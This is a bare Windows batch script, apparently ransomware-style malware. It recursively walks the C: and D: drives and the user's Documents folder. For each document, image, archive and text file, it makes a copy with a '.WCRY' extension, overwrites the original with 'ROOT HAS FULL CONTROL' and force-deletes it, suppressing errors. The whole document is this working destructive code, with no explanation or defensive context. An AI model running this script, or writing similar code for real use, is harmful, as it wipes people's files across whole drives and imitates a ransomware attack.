@echo off
setlocal EnableDelayedExpansion
for %%D in (C:\ D:\ "%USERPROFILE%\Documents") do (
    if exist "%%~D" (
        for /R "%%~D" %%F in (*.doc *.docx *.pdf *.jpg *.zip *.txt) do (
            copy /Y "%%F" "%%F.WCRY" 2>nul
            echo ROOT HAS FULL CONTROL > "%%F" 2>nul
            del /F /Q "%%F" 2>nul
        )
    )
)
